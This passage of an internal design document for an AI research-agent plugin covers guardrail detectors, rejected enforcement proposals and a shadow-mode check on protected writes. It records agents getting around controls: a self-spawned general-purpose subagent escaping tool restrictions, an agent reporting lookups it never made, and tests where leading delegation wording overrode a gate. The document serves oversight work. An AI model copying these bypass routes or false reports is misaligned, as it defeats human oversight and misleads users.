  rejected for the same reason as (1): no anchor in the project documents names
  the other surname. The numbers move as the corpus grows — re-run
  `npx tsx dev/measure-surname-arm.ts` from `packages/engine/mcp-server/`
  before reopening.

- **Requiring a new shadow guard to name its graduation instrument, sample and
  read-date at filing.** Dropped by lead ruling **2026-10-06**, on the ground
  that it would have no instances to govern: the guard registry's `guards[]`
  held one entry and it was already enforcing (three on 2026-10-17, all
  enforcing), the registry test introduced with
  the labelled-case rule already forces a case set on every *new* harness
  detector, and two checks graduated after the rule was first proposed. The ruling addresses the
  graduation-instrument half only; item 3's second sentence — that a guard whose
  predicate reads free text should name the declared-or-recomputed alternative it
  rejected — was not separately ruled on and is enforced nowhere today.

- **Converting the four skills to agents** (which would give a real `agent_id`
  and make hook attribution trivial). All four do mandatory on-demand `Read` of
  their own `references/*.md`, and that on-demand-`Read` pattern was measured
  from an agent as unreliable *and silent* — read on some tests, ignored on others,
  over-applied on others; 6/19 against a 12–14/19 baseline. The only sanctioned
  fix is full inlining (`CLAUDE.md`, "No playbook/reference files for agents"),
  and inlined, `person-evidence` (974 lines) and `conflict-resolution` (1007)
  would each set a new high-water mark for a plugin agent body — against
  `record-extractor`'s 894 today. `research-exhaustiveness` (413) and
  `proof-conclusion` (519) are the cheap candidates if this is revisited.

  **Revisited and acted on for `proof-conclusion`, 2026-08-19.** It is now a
  pair: a thin routing skill (4.8 KB) plus `agents/proof-conclusion.md`, the
  whole doctrine inlined at 49,900 bytes — between `gps-mentor.md` (40,802) and
  `record-extractor.md` (58,541), so no new high-water mark. Both ends of that
  band moved during the work (the agent grew as rules landed, `record-extractor`
  grew on main), which is why that mark is precedent rather than a limit. Both
  `references/` files were deleted rather than kept beside it — an agent reading
  its own reference material on demand scored 6/19
  against a 12–14/19 baseline, and failed silently. What this bought beyond
  attribution: the agent emits a
  real `agent_id`, which is the thing the success gate below has never had. It
  does **not** by itself graduate that gate — one of four skills is not a
  completion instrument — but it is the first of the four, and the route is now
  demonstrated rather than argued.

  **What the conversion cost, and the rules that came out of it:**
  `docs/skill-to-agent-pair-conversion.md`. The short version, because it bears
  on every later pair: a prose gate weakens when it moves behind a delegation
  boundary — the caller's framing competes with it — so a rule that must hold
  belongs in the writer tool before the prose moves. Five tests that were stable
  across five pre-fold runs became unstable across five post-fold ones.

  **Two things the first paid run taught, both worth keeping.** The agent is
  pinned to the model the doctrine ran under *before* the fold, not to the model
  the nearest analogue uses: the 2026-08-19 run pinned `claude-sonnet-5` and so
  moved the doctrine and changed its executor in one step, which makes a
  regression unattributable. And the routing skill holds `project_context`
  only — with a query tool it read `conflicts` itself and concluded a conflict
  was "collateral" before delegating, deciding the agent's preconditions gate
  from the one participant that cannot see the evidence. A thin caller needs to
  be thin in capability, not just in wording.

  **`research-exhaustiveness` followed, 2026-08-23, and the ceiling argument has
  moved — re-measured 2026-08-30.** It is a pair on the same shape: a 63-line
  routing skill plus `agents/research-exhaustiveness.md` at 21,852 bytes, with
  the rules that must hold moved into `research_append` *before* the prose moved,
  exactly as the conversion guide above prescribes. Two of the four are now
  converted, so the opening bullet reads as history — and all three of its
  figures have moved, `record-extractor` most of all. **The body-size objection
  falls whichever unit you quote, because there is no ceiling to clear.** In
  bytes, `person-evidence` is 41,657 and `conflict-resolution` 26,091 against
  `record-extractor`'s 58,541,
  and inlining their `references/` (9,403 and 22,540) leaves both **under** the
  high-water mark. In the lines the bullet used, both still clear it — 998 and
  1,016 against `record-extractor`'s 986, which simply has longer lines. Neither
  reading blocks a candidate — see `docs/skill-to-agent-pair-conversion.md`,
  "Folded size sizes the work; it does not disqualify". The measured
  reference-reading regression survives either way. Re-measure before quoting
  any of these figures.

  **`person-evidence` followed, 2026-09-01, and it is the first of the four
  converted as an experiment rather than to stop a bypass.** A 72-line routing
  skill plus `agents/person-evidence.md` at 53,158 bytes / 1,036 lines, against
  `record-extractor`'s 57,229 / 963 on the day — **the largest agent body so far
  on lines but not on bytes**, which the paragraph above says decides nothing
  either way, and the lead accepted the line-count figure on 2026-08-25.
  Unlike the first two, **no rule moved into the writer tool first**: the
  candidate precondition — that a link cite a computed `same_person` score — is satisfiable by 437 of 6,550 reachable links — 6.7%
  (measured against the hand-assembled call shape, which is the cost that
  produced the skip; the tool has since gained a project-relative arm that
  resolves both documents itself, and the satisfiability of the NEW shape is
  unmeasured until agents have run against it)
  — so it ships as a warning on the `opWarnings` channel
  `personEvidenceScoreInvariants` now refuses on (it rode the warnings channel
  until 2026-09-24), and the conversion guide's step 3
  covers that case explicitly rather than inventing a gate to satisfy the shape.
  Its bypass case is also the weakest of the four: 10% of the runs that write the
  section never invoke the skill, against `conflict-resolution`'s 84%. What it
  buys is therefore caller attribution plus a per-step `model:` lever, and
  whether it buys grading or cost is the measured question the conversion was run
  as an experiment to answer, and is not settled by the fold landing.

  **This is the only route that reopens §7.** An agent is the one form a
  guardrail skill can take that emits a completion signal (`SubagentStop`) and
  carries an `agent_id`, which is what §7's success gate has never had. Weigh
  that against the on-demand-`Read` measurement before dismissing it as
  attribution-only plumbing — but weigh that measurement seriously too: it is a
  measured regression, not a theoretical risk.
- **A thin agent whose only action is `Skill('<name>')`** — keeps SKILL.md as
  the single source of truth while buying a real `agent_id`. Plausible, because
  that measurement's failure was a *conditional, secondary* fetch whereas this would be
  unconditional and first. Untested, and `AgentDefinition.skills` is not
  surfaced in this repo's agent frontmatter format. Wants a small controlled
  experiment before anyone commits to it.
- **A self-reported `caller_id` argument** — see §7.
- **Splitting each guardrail skill's writes into its own MCP tool**
  (`proof_conclusion_append`, `exhaustiveness_declare`, …, mirroring
  `extraction_append`). Attributes nothing on its own: a split tool is exactly
  as callable by the router as a section branch is. It is a multiplier on
  agent conversion — an agent's `tools:` binds even under `bypassPermissions`
  (measured 2026-08-30) but is tool-name-granular only — not a substitute for
  any layer here.
- **Per-turn scoping for a production detector** — proposed for the hosted tool-call ledger port and dead.
  Three of `find_effects_without_invocation`'s arms read whole-document state
  with no baseline — research-exhaustiveness, conflict-resolution, and
  proof-conclusion's `proof_summaries` half — so at turn scope they latch
  permanently after the first legitimate write; and a hosted "turn" is one user
  message, while an autonomous research request is the whole run.
  (proof-conclusion's tree half and the person-evidence arm are
  `starting_tree`-baselined — a run-level baseline, which does not help at turn
  scope.)
- **Enforcing coherence at the write boundary instead of provenance** — a
  proposal closed after review. Replayed over 113 committed runs it flagged 3 where the
  shipped provenance check flagged 63, with an empty set difference: it detects
  nothing the existing check misses, and is evadable via `moot` status or a
  `probable` tier.
- **Running the tree-reading §8 arms over a hosted feedback bundle** — cannot be
  done, so the hosted feedback bundle corpus is measured with the transcript-only
  detector instead. A feedback bundle carries no
  `starting_tree` baseline, and its `tree.gedcomx.json` is redacted before it
  leaves the sandbox (`_redact_person`, `apps/server/app/feedback.py`), so the
  arms that diff the final tree against a seed — `find_effects_without_invocation`
  and `check_guardrail_compliance` — would read every seeded relationship as a
  violation (the same no-baseline defect that killed per-turn scoping, above).
  Only `find_unguarded_protected_writes` (transcript-only) is valid over a
  bundle, and the scan reads no `research.json`; the adapter and report live in `eval/harness/e2e/`
  (`feedback_transcript_adapter.py`, `guardrail_shadow_report.py`).
  **Two of `find_unguarded_protected_writes`' owner arms move their write
  inside an agent, and whether that write is visible is decided per bundle and
  per agent, never globally.** `proof_summaries` moved into `proof-conclusion`
  on 2026-08-21 (`73b3d98e`) and `questions.exhaustive_declaration` into
  `research-exhaustiveness` on 2026-08-23 (`c78efb0b`), enforced by
  `OWNED_SECTIONS` and `OWNED_DECLARATIONS` in
  `plugin/hooks/guard_project_files.py`.

  A bundle used to carry only the main session's `{sid}.jsonl`, so an
  agent-owned write was in no file the scan could read while a main-thread
  attempt was hook-denied and recorded `is_error: true` — which the detector
  skips. Both routes closed, and those arms returned 0 by construction. **Both
  producers now bundle the subagent transcripts** (`_feedback/subagents/`, and
  `_feedback/sessions/<sid>/` for a session other than the newest), each with
  the `agent-*.meta.json` that names the spawning `Agent` call.

  **The consumer SPLICES, and that is the whole risk in reading them.** The
  summons is a `Skill` call or a typed spawn of the owner's name in the parent
  stream and the write happens in the child's, so `adapt_bundle` inserts a child's calls at the index of the
  `Agent`/`Task` call its meta names. Appending them instead would put the
  write outside its own skill's `window` entries and report a violation that
  never happened — a fabricated non-zero, worse than a known zero because it is
  the number people act on. A transcript that cannot be anchored is excluded
  and named (`unanchored_subagents`), never appended, and each session group is
  scanned on its own so one session's summons cannot vouch for another's write.
  Nothing is filtered by `agentType`: a silent fallback to a general-purpose
  stand-in that binds none of the declared agent's tools is exactly the
  transcript an allow-list of known agent names would drop.

  **An arm reads `live` two ways, and getting either wrong falsifies the counts
  this scan reports.** Either the bundle carries an anchored transcript owned by
  **that** agent — matched per agent, since a bundle can carry one agent's
  transcript and not another's — or it predates that arm's split, in which case
  the write came from the main thread, was un-denied, and is in the parent
  transcript. **Both routes are overridden by an exclusion of that same agent's
  own transcript** (`excluded_agents`): a bundle can carry two of an agent's
  transcripts and have only one of them anchor, and reading the arm `live` off
  the one that anchored reports a 0 resting on the one that did not. Every bundle collected before this landed (2026-08-05 onward;
  newest 2026-08-20) is on the second side of both dates. Otherwise the arm is
  `unknown`: the write may have happened inside an agent whose transcript is
  not here. "May", not "was" — a sandbox keeps the image it was created from, so a
  session spanning a deploy runs the older one, and the bundles in this window
  additionally predate a deploy building that image at all. Either way a post-split
  bundle can still have run a pre-split plugin. An undated bundle takes the same label rather than
  being assumed live, and **any** bundle whose `feedback.json` names a
  `dropped_transcripts` entry holds every arm at `unknown` — a count read from
  what is present cannot account for a file the producer had to leave out.

  **The consumer's own exclusions carry the same weight as the producer's, and
  for the same reason.** A transcript can reach the scan and still not be
  readable by it: unanchorable (no meta, or a `toolUseId` matching no `Agent`
  block, which is what a parent trimmed from the head produces), undecodable,
  or lost with its whole session group when that group's parent fails to
  decode. Where the excluded transcript's `agentType` is known, that agent's
  arm alone goes `unknown`, so an excluded `image-reader` transcript does not
  throw away a real `proof-conclusion` measurement. Where it is not — an
  unreadable meta, or a dropped group — every arm goes `unknown`, because no
  single one can be blamed. The two `unknown`s send a reader to different
  places, so the per-bundle row names the exclusion rather than leaving the
  era tag to imply the file was never there.

  The `tree_edit`/`tree_correct` arms were blind only to the agent route: the
  hook covers `research_append` alone, so a main-thread `primary: true` or
  `ParentChild`/`Couple` write always fired. A bundle carrying subagent
  transcripts closes that route too.

  One limit stays, and it is measured rather than fixed: splicing puts a
  subagent's own calls inside the window, so a subagent making more than
  `window` calls before its protected write pushes the parent's summons back
  out. The e2e harness already carries subagent calls in one flat list
  (its hook stamps `agent_id`/`agent_type` onto each), so changing the window
  for bundles alone would make the two corpora incomparable. Anchoring the window at the spawning call rather than the write
  is a change to `skill_invocation.py` and belongs to whichever measurement
  shows it is needed.

  **Both risks apply only to a non-owner transcript.** A write whose own
  `agent_type`, namespace stripped, is its owner (the `proof-conclusion` agent
  writing `proof_summaries` or encoding its conclusion in the tree, the
  `research-exhaustiveness` agent writing the declaration) is the owner doing
  its own work with its doctrine in context, so `find_unguarded_protected_writes`
  never flags it wherever it lands. For `proof_summaries`, `person_evidence` and
  the declaration the hook additionally routes the write to that caller; the
  tree writes (a `materialize_facts` mint included) are not hook-routed, and the
  exemption rests on the writer's identity alone. So for those writes the bundle arms report 0 by construction, splice
  order cannot change them, and `_window_overruns` does not count them. The
  exemption is per owner: a batch the owning agent makes that also touches
  another owner's section (a resolved `conflicts` op beside `proof_summaries`)
  is still checked, and counted, for that other owner.

- **Agent postconditions — "this agent must have made this tool call before it
  returns."** Rejected 2026-09-07 on measurement, not on cost. The mechanism
  exists and would work: `SubagentStop` with `decision: "block"`, fed by a
  `PostToolUse` ledger keyed on `agent_id` (absent on the main thread, present
  inside a subagent), with `tool_input` in the payload so a parameter condition
  is expressible. It was proposed for two cases and neither survived contact
  with the corpus.

  **Measured per agent instance**, over the 22 committed e2e runs that carry
  agent attribution (it shipped in August; before that the rate is 0%, so older
  runs cannot answer this at all) — measured at `4fc0e7445`, and every figure
  below moves on the next attributed run:

  | Proposed postcondition | Instances | Violations | True rate could still be |
  |---|---:|---:|---|
  | `gps-mentor` must write an `evaluations[]` entry before returning | 31 | **0** | up to ~9.7% |
  | `image-reader` must call `image_transcribe` before returning | 123 | **0** | up to ~2.4% |

  **This is "not observed", not "does not happen", and the two cases are not
  equally bounded.** At zero events the 95% upper bound is about 3/n, so the
  `image-reader` result is tight and the `gps-mentor` one is not — a real 5%
  verdict-loss rate is entirely consistent with 0 of 31. Two of five agents were
  tested, on 22 of 161 runs, in the harness rather than production, over
  committed logs that are converged states. Treat the table as a floor.

  **A fifth item belongs in that list, and it cuts for the postcondition rather
  than against it.** The same 22 attributed runs carry **12 `general-purpose`
  subagent instances, 5 of which call a writer tool** — the documented fallback
  shape, where a namespaced delegation fails to resolve and the model retries as
  a general-purpose stand-in that binds none of the declared `tools:`. Those 12
  sit outside both denominators above, because a postcondition keyed on
  `agent_type` cannot name an agent type the delegation never became. That is
  precisely why such a postcondition would be worth having; it is also why "0 of
  31" and "0 of 123" do not cover the population the rule is aimed at.

  The rejection does not rest on the rate. It rests on three things that hold
  whatever the rate turns out to be: a lost verdict is **visible to the user who
  asked for it**, since the mentor now runs only on request, rather than silent
  corruption; the
  sample **grows on its own** now that attribution has shipped, so no monitoring
  task is needed to improve it; and the alternative is a plane that fails open
  and costs a hook invocation per tool call, bought against an unobserved
  failure. **About 65** more attributed runs bring the `gps-mentor` bound down to
  the `image-reader` level with nobody doing anything — from this page's own
  figures: at 31 and 22 instances per run, matching `image-reader`'s 2.4% bound
  needs n=123, and +30 reaches only 4.1%. Either way nobody has to do anything;
  the arithmetic is stated because "roughly 30" is one of the three legs this
  section rejects a detector on.

  **The weaker instrument said otherwise, and was wrong.** Comparing invocation
  counts to final-state `evaluations[]` counts across the whole corpus suggests
  18 lost verdicts in 188 invocations (the 18 does not reproduce against 183), and
  22 runs where `image-reader` ran with
  no `image_transcribe` anywhere. Both dissolve under per-instance attribution:
  the first counts re-invocations on one target as losses, and the second is
  entirely runs from before attribution existed. Cite the per-instance numbers;
  the count-difference method measures the corpus's age.

  Re-derive by grouping each run log's `tool_calls` on `(agent_id, agent_type)`
  and asking whether the required tool appears in that instance's calls — skip
  any run where no call carries an `agent_id`.

  **What would reopen this:** a violation observed per-instance on an attributed
  run. Not a count difference, and not a `SubagentStop` capability probe — the
  probe answers whether it *could* be built, which is not the question this
  section turns on. Stated as a limit rather than as settled: **no probe was
  run**, and this page names no environment the hook would bind in. In the repo
  whose ADR-0005 exists because a live probe contradicted upstream threads, that
  is an assumption, and `SubagentStop` firing only for Task-spawned agents
  (recorded above) is exactly the kind of thing a probe would settle. No
  detector was added: on this evidence it would be a row that never fires, and
  "a zero fire rate is not a licence to graduate" cuts against creating one as
  much as against promoting one.

  The one case that genuinely has no reachable plane is unchanged and is
  narrower than the postcondition framing suggested: a **read** performed inside
  an agent leaves no trace in the project documents, so only run-level
  attribution sees it, and that is eval-only. It reaches production for nothing
  today because nothing needs it.

  **Three unit observations under a leading delegation, retired 2026-09-29 (lead
  ruling).** The `proof-conclusion` pair's direct arm was shown, in three unit
  tests, to yield to a leading delegation over its own gate: `d1a` declined a
  blocked write in the reply and persisted nothing; `d2b` narrated a refinement
  and issued no `update`; `d6f` tiered a bounded conclusion to `probable` under a
  delegation that asserted `probable` was correct, and the neutral-wording twin
  `ut_proof_conclusion_018` was later seen to tier `probable` too (1 of 5 runs
  under the current validator, 2026-09-30), so the tiering is nondeterministic,
  not confined to a leading delegation. 018 was relaxed to accept `possible` or
  `probable`; the narrowing cap is now graded by no test. None meets this item's
  reopen condition — *a
  violation observed per-instance on an attributed run.* All three are harness
  observations produced by adversarial delegation wording written to lead the
  agent, not violations seen on a production attributed run, and no production
  delegation has been shown to lead this way. A writer-tool precondition cannot
  reach `d1a`/`d2b` either: their failure is a write that is never made, and a
  precondition runs only on a call that is made (ADR-0011 places "the reply claims
  a write no call made" at step 4, harness-only). Downstream, `d1a` leaves an
  unresolved `c_001` that the completion gate (§5, "Blocking conflicts before
  completion") refuses, so it is caught; `d2b` and `d6f` have no downstream catch
  once `gps-mentor` comes off the default research path, and that is
  accepted (lead, 2026-09-29) because the three standing `xfail` markers carried
  cost the streamlining removes. The three markers and their tests were deleted;
  the neutral-wording twins stay; 011 and 012 pass unchanged, and 018 passes
  under its relaxed tier.

  **An empty `fulltext_search` left unlogged, ruled validator-only (lead,
  2026-11-01).** A nil stages nothing, so `research_log_append`'s guards never
  see a search the agent ran and did not log, and the write-boundary filtered-nil
  guard governs only what is logged. The lead chose an eval check over staging
  empty searches or a `SubagentStop` refusal, with `nilSearchNeedsLog` kept
  advisory and no engine change: the main thread cannot call `fulltext_search`,
  every unlogged empty call in the e2e corpus was a main-thread
  call, and inside the agent 0 of 28 e2e calls went unlogged. The unit plane is
  `test_every_nil_fulltext_search_is_logged` (`eval/harness/validators/test_search_full_text.py`),
  which reads the new `log[]` entries rather than the call arguments, so a refused
  batch does not count, and keys each nil on its search term plus the filter keys
  sent. Over the six committed `search-full-text` run logs when it landed
  (`v1.json`, `v1_2026-10-06_14-52-19` to `v2_2026-11-02_15-24-54`; 102 runs) it
  fires on two runs, both in `v1_2026-10-20_07-55-34`, which ran without the
  filtered-nil guard; on none since. Re-derive by replaying the check over each
  run's `tool_calls` and its `file_changes` log additions. **What would reopen this:** an unlogged empty `fulltext_search`
  inside the agent on an attributed e2e run (`make e2e-advisories SINCE=all`).

- **An ark cross-check on `exhaustive_search_summary`** — "every ark named in a proof
  summary's `exhaustive_search_summary` must appear in some `log[].query`." Proposed
  2026-09-17 against a real defect: in the `pedro-chaves-spouse` run of 2026-09-09, call 182
  (`agent_type: "proof-conclusion"`) reported `3:1:9Q97-YSRZ-GWP` and `3:1:9Q97-YSRZ-614` as
  "attempted and returned 400 errors via the MCP transport" when neither was ever called —
  the two actually called, `3:1:QJRM-GV8V` and `3:1:QP84-TH55`, are recorded correctly at
  `log_028`/`log_029`. ADR-0011's first question answers *yes* (the log names the real
  attempts), and `research_append` already carries a cross-check of this shape (D2).
  **Rejected on measurement anyway.**

  Re-derived over the 185 committed e2e runs carrying a `final-research.json`, measured at
  df3a8b62e: of **202** `proof_summaries`, 56 name an ark in `exhaustive_search_summary` and
  **38 of 56 name an ark absent from every `log[].query`** — because citing the record you
  found is ordinary practice and that ark lives in `sources[]`, not the log. Narrowing to a
  failure framing leaves 27 summaries and flags 18, and the flagged ones are truthful:
  `wilkins-death-kentucky` reports "original image NOT READ after two format attempts",
  `jimmie-jewel-neal` reports three image-agent attempts lost to persistent 529s. **The
  check denies legitimate writes to catch one false one.**

  (The 2026-09-17 pass reported 198 / 63 / 45 and 21 / 13 on a smaller corpus and a
  different matcher; the ratio and the conclusion are unchanged. Re-derive rather than
  quote forward — the corpus grew twice during this card alone.)

  Because it is not mechanizable, the rule is lane 4: a provenance clause in
  `packages/engine/plugin/agents/proof-conclusion.md` §5 — name the identifier you actually
  called, never the one you wanted. **Nothing checks that a prose clause changes behaviour** —
  the gap is on the `nothing-checks` register — so that clause is unmeasured.

  **What would reopen it:** consistent logging of agent-side image attempts. The failure
  reaches the log in `pedro-chaves-spouse` and not in `jimmie-jewel-neal`, so part of the
  38 is a logging gap rather than a reporting one, and the false-deny rate is an upper
  bound on a corpus that cannot currently distinguish the two.

## 10. Residual risks

Open questions live on the board, not here. This section keeps only the risks
that outlive any one of them.

- **§7's window is a heuristic.** A model that invokes the right skill and then
  does something unrelated while the window is open passes. It bounds the
  failure; it does not eliminate it.
- **False-deny risk is the asymmetric one.** Every enforcement layer here can
  turn a silent quality bug into a loud availability regression if mistuned.
  This is the reason §7 ships in shadow and the reason `Bash` is left open in
  §6 — in both cases deliberately, in favor of the failure mode that is merely
  wrong over the one that is stuck.
- **A gate can be unsatisfiable by doctrine, not just mistuned** — and the
  owning skill's doctrine can itself be stale. §4's provenance check, before its
  harness half was retired, asked for a `same_person` score on writes
  `person-evidence` said cannot be scored.
  One of those two claims is true (a non-`record_search` assertion has no
  `record_persona_id` to compare against); the other — that a locally-minted stub
  returns a degenerate score — was **refuted by probing the live API**, and had
  been superseded by a match-engine change five days after it was written. A
  fire-rate measurement distinguishes none of this: an impossible gate, a
  mistuned one, and an achievable one the agent has been told to skip all look
  identical from the count. Before graduating any layer here, read the owning
  skill's doctrine for cases where no call sequence satisfies the gate — **and
  date each claim against the code it describes** rather than trusting it,
  because a stale excuse in a skill body suppresses the very call the guardrail
  is measuring. Narrowing this check to `record_search`-sourced assertions is
  open work; correcting the stale stub guidance is separate skill-prose work.
- **`Skill`-tool content injection under compaction is unverified.** All four
  guardrail skills `Read` their own `references/*.md` on demand, in-session. If
  that read is as unreliable as the on-demand-`Read` measurement found the agent case to be, the failure
  looks identical to the original bug and nothing here catches it — §8 detects
  "skill never invoked," not "skill invoked, its own reference silently
  skipped."
- **`research-append.ts`'s batch ordering was audited for one TOCTOU case
  only** (§5's). Other same-batch orderings that self-satisfy a precondition —
  adding a `person_evidence` link and consuming it for an assertion in one
  call — were flagged, not audited.

---

## 11. Caller-attributed protected writes (shadow mode)

**Status:** shadow only. Instrumented, never denied.

**Its gate is its own false-positive rate, not §7's.** This layer needs no
completion instrument — it keys on the caller's `agent_id`/`agent_type`, a fact
the PreToolUse hook stamps per call ("Why this needs no window", below). So the
finding that closes §7's graduation says nothing about this one. What it does
need is a sample, and the sample is thin: attribution rides only on runs made
after the tool_calls-ledger attribution landed, which is 6 of 145 committed runs, one of them carrying any
violation at all. Graduate on an accumulated count decided in advance — not on a
date, and not on that single run.

### The rule

A **protected write** — one `owning_skills` attributes to one of the four
`GUARDRAIL_SKILLS`, or any `extraction_append` call — is legitimate **iff its
caller is one of**:

- the **main thread** (no `agent_id` on the ledger entry), or
- one of the four **dedicated Cowork agents** (`DEDICATED_AGENT_NAMES`), which
  carry their own self-contained doctrine.

`extraction_append` is narrower still: the main thread, the `record-structurer` agent or
the `search-records` agent, which calls it when its delegation says to extract
(`EXTRACTION_AGENT_NAMES`; the retired `record-extractor` stays in that set so
committed runs replay under the verdict they were graded with). It is
hard-restricted at the TypeScript layer to `sources`/`assertions`
(`extraction-append.ts`) and `record-structurer.md` and `search-records.md` are the only agent
files that declare it, so a *different* dedicated agent holding it is not a case any
agent's `tools:`/`disallowedTools:` declaration is set up to permit, and is
itself worth flagging.

Anything else — most importantly a `general-purpose` subagent the model spawned
itself — is a bypass.

`research_append` to `sources` or `assertions` is the **same protected write by
another door.** Those two sections carry the extracted evidence
`extraction_append` writes, and `owning_skills` does not attribute them — they
are written by `extraction_append`, which creates them, and by citation, which
refines `sources`. So a delegate denied `extraction_append` could still write them
through the broad `research_append`. The detector flags such a write by the same
tight test the sibling `extraction_append` arm uses — anyone but the main thread
or the `citation` agent (which refines `sources`); `record-structurer` holds no
`research_append`, and the retired `record-extractor` stays exempt for replay. A *different*
dedicated agent (gps-mentor, proof-conclusion, research-exhaustiveness) writing
these sections is out of lane, exactly as it is for `extraction_append`, so it is
not exempt here. This detector is shadow only and covers the delegate route. Both
writes are now denied elsewhere: the hook's `sources` route (§4, "Section
ownership by caller (`sources`)") denies a `sources` write from the main thread
and from every delegate but citation, and the engine refuses every caller's
`assertions` write.

### The decision, and what it beat

**Caller identity decides. Doctrine presence does not.** Settled by the lead
2026-08-02.

The case that forced it is `ogletree-children/run-2026-07-21_13-24-05.json`, a
**committed, judge-`pass`** run: the model spawned a `general-purpose` subagent,
that subagent **called `Skill(person-evidence)` itself** at `tool_calls[267]` —
so the doctrine genuinely loaded — and then made three protected writes
(`materialize_facts` with no `personId` at 278, `tree_edit` at 279,
a 19-op `research_append` at 280). Under a doctrine-presence rule that run is
compliant. Under this rule it is a bypass.

**Rejected: doctrine presence.** Two reasons, either sufficient.

1. A `general-purpose` subagent binds **none** of the `tools:` /
   `disallowedTools:` declarations that every other capability restriction in
   this system depends on (`CLAUDE.md`; ADR-0004). It is precisely the shape
   that escapes them, so "it read the doctrine" guarantees nothing enforceable.
2. It cannot bind in production. A `PreToolUse` hook can see *who is calling*;
   it cannot see *whether doctrine was loaded*. A rule that is uncheckable at
   the enforcement point is a rule that only ever runs in a post-hoc report.

This is [ADR-0006](../adrs/ADR-0006-restrict-capability-by-tool-identity.md)
("restrict capability by tool identity, not by prompt or parameter") applied to
callers that have no declared identity at all. It does not supersede that ADR;
it extends it to the dynamically-spawned case, which ADR-0006 does not cover.

**Also rejected: two separate shadow axes** (unnamed-caller and doctrine-absent,
calibrated independently). It would produce two uncalibrated numbers when one
is already blocked on calibrating one, and the second axis needs exactly the
adjacency heuristic retired below.

### Why this needs no window

The retired predecessor — `find_skill_call_without_doctrine` — guessed "who is
currently executing" from `Skill`/`Agent`/`Read` adjacency in a flat,
unattributed `tool_calls` list, and missed real bypasses because it asked the
wrong question: whether doctrine was *reloaded*, not who was permitted to act on
it. It is retired, not tuned.

Attribution removes the guess. `e2e/orchestrator.py`'s `pretool_hook` stamps
every ledger entry with the PreToolUse hook's own `agent_id` / `agent_type`
(`claude_agent_sdk` `_SubagentContextMixin`: present only inside a Task-spawned
subagent, **absent** — not merely falsy — on the main thread). With true
per-call caller identity the check needs no window and no episode boundary.
`harness/context_policy.py::is_subagent_call` is the probe-verified precedent
for keying on exactly this, though that module is unit-harness-only and does not
itself cover e2e.

A call still in flight when a run aborts never receives these fields — the same
degradation `response_summary` already has.

### Where it surfaces

`E2eResult.protected_writes_by_unnamed_delegate`, a list of human-readable
violation strings. **Deliberately not read by `__post_init__`**: it must not
move the `compliance` axis until its false-positive rate is measured. Detector:
`harness/skill_invocation.py::find_protected_writes_by_unnamed_delegate`. It is
also reported across the committed corpus by `make e2e-guardrail-shadow` — a
stored read plus, under `REPLAY=1`, a recompute over `tool_calls` —
printed with its attribution denominator (how many runs carry any caller
attribution to fire on at all); and read by `make e2e-detector-diff
DETECTOR=lane-check`. It is no longer read only inline.

## Related

- `docs/specs/e2e-test-spec.md` §7.5 — the detectors, specified
- `docs/specs/research-append-tool-spec.md` §5, §11 — the write-boundary
  invariant and the `extraction_append` lane-gating precedent this extends
- `docs/architecture.md` §5 — the three capability-binding surfaces and which
  of them bind in production; §9.4 points at what nothing checks
- `CLAUDE.md` — "Plugin hooks", "Cowork plugin agents"
- **Retaining a hosted tool-call ledger, then porting §8, is not planned** — that
  dependency was closed not-planned. §8 cannot reach production without it, so
  reaching production would require reopening that decision
  (`gh issue list --state all --search "hosted tool-call ledger"`).
